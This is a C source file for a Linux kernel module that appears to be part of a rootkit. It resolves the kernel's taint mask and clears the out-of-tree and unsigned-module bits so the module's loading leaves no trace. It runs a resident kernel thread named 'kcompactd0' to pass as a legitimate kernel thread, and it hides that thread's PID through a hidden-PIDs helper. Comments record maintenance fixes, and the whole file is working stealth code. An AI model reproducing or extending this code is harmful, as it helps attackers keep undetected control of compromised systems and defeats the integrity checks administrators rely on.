#include "../include/core.h"
#include "../include/reset_tainted.h"
#include "../include/hidden_pids.h"
#include "../ftrace/hook_helper.h"

#define RESET_THREAD_NAME "kcompactd0"

static struct task_struct *cleaner_thread = NULL;
static unsigned int *taint_mask_ptr = NULL;

/* Bits introduced by loading this out-of-tree, unsigned module:
 * TAINT_OOT_MODULE (12) and TAINT_UNSIGNED_MODULE (13).  Clear only those
 * bits so a host that already had an unrelated taint (e.g. nvidia/zfs)
 * does not become implausibly taint=0. */
#define NCH_TAINT_OWN_MASK ((1u << 12) | (1u << 13))

static notrace void reset_taint_mask(void) {
    unsigned int v;

    if (!taint_mask_ptr)
        return;
    v = READ_ONCE(*taint_mask_ptr);
    if (v & NCH_TAINT_OWN_MASK)
        WRITE_ONCE(*taint_mask_ptr, v & ~NCH_TAINT_OWN_MASK);
}

static notrace int zt_thread(void *data) {
    reset_taint_mask();

    /* v7 (6.1 fix): the thread used to return immediately, which freed
     * task->kthread while our module kept the task_struct pointer. A
     * later kthread_stop() then dereferenced NULL and oopsed the rmmod
     * path. Stay resident until told to stop. */
    while (!kthread_should_stop()) {
        set_current_state(TASK_INTERRUPTIBLE);
        schedule_timeout(HZ * 30);
    }
    __set_current_state(TASK_RUNNING);
    return 0;
}

notrace int reset_tainted_init(void) {
    taint_mask_ptr = (unsigned int *)resolve_sym("tainted_mask");
    if (!taint_mask_ptr)
        return 0;  /* graceful: symbol may not be in kallsyms on Ubuntu 6.8 */

    /* Clear synchronously in module_init: the asynchronous kthread left a
     * nonzero-taint window after insmod returned.  Keep the kthread only
     * as the resident stop-safe companion for the rmmod path. */
    reset_taint_mask();

    cleaner_thread = kthread_run(zt_thread, NULL, RESET_THREAD_NAME);
    if (IS_ERR(cleaner_thread)) {
        long e = PTR_ERR(cleaner_thread);
        cleaner_thread = NULL;
        return (int)e;
    }

    add_hidden_pid(cleaner_thread->pid);

    return 0;
}

notrace void reset_tainted_exit(void) {
    if (cleaner_thread && !IS_ERR(cleaner_thread)) {
        kthread_stop(cleaner_thread);
        cleaner_thread = NULL;
    }
}
